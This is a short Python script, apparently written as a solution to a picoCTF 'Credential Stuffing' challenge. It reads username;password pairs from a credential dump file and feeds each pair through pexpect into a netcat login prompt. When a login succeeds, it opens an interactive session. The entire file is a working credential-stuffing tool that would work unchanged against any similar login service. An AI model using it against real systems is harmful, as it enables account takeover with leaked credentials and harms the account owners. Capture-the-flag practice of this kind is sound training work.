#!/usr/bin/python3
import pexpect
import os

#this script is for the challenge "Credential Stuffing" on picoCTF

red = "\033[91m"
green = "\033[92m"
reset = "\033[0m"
command = input("Paste netcat command here: ")
def brute():
    # execute the netcat command to connect
    with open("creds-dump.txt", "r") as file:
        for creds in file:
            if ";" in creds:
                session = pexpect.spawn(command)
                #split the username and the password combo from the file and use them to send to the connection
                usernames, passwords = creds.strip().split(";", 1)
                session.expect('Username: ')
                session.sendline(usernames)
                session.expect('Password: ')
                session.sendline(passwords)
                result = session.expect([
                    'Invalid username or password',
                    pexpect.EOF,
                    pexpect.TIMEOUT
            ])

            if result == 0:
                print(f"{red} [FAIL] {reset} {usernames}:{passwords}")
            elif result in [1, 2]:
                print(f"{green} [SUCCESS] {reset} {usernames}:{passwords}")
                print(session.before.decode(errors="ignore"))
                session.interact()
                break  # break loop after success


if __name__ == "__main__":
    brute()

